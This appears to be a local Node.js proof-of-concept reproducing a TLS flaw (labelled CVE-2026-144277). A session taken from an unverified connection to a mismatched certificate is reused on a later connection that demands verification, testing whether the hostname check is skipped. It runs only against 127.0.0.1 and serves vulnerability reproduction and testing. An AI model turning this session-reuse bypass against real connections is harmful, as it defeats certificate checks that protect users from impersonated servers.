// CVE-2026-144277 shape: reuse a session from a connection whose identity check failed. Author: Sandeep Belgavi.
// Local only: one TLS server on 127.0.0.1 with a certificate for other.test; the client asks for books.test.
'use strict';
const tls = require('node:tls');
const fs = require('node:fs');
const path = require('node:path');
const pki = path.join(__dirname, 'pki');
const ca = fs.readFileSync(path.join(pki, 'ca.pem'));
const server = tls.createServer({
  key: fs.readFileSync(path.join(pki, 'other.key')),
  cert: fs.readFileSync(path.join(pki, 'other.pem')),
  maxVersion: process.argv[2] || 'TLSv1.2',
}, (s) => { s.end('hello\n'); });

function connect(opts) {
  return new Promise((resolve) => {
    let session = null;
    const s = tls.connect({ host: '127.0.0.1', port: server.address().port, servername: 'books.test', ca, ...opts });
    s.on('session', (x) => { session = x; });
    s.on('secureConnect', () => {
      const r = { authorized: s.authorized, authorizationError: s.authorizationError || null, reused: s.isSessionReused() };
      s.on('data', () => {});
      s.on('end', () => setTimeout(() => resolve({ ...r, session }), 20));
    });
    s.on('error', (e) => resolve({ error: e.code || e.message }));
  });
}

server.listen(0, '127.0.0.1', async () => {
  const first = await connect({ rejectUnauthorized: false });
  const second = await connect({ rejectUnauthorized: true, session: first.session });
  const fresh = await connect({ rejectUnauthorized: true });
  const strip = (r) => { const { session, ...rest } = r; return { ...rest, gotSession: !!session }; };
  console.log(JSON.stringify({ node: process.version, maxVersion: process.argv[2] || 'TLSv1.2',
    first_unverified: strip(first), second_verified_with_session: strip(second), fresh_verified: strip(fresh) }));
  server.close();
});
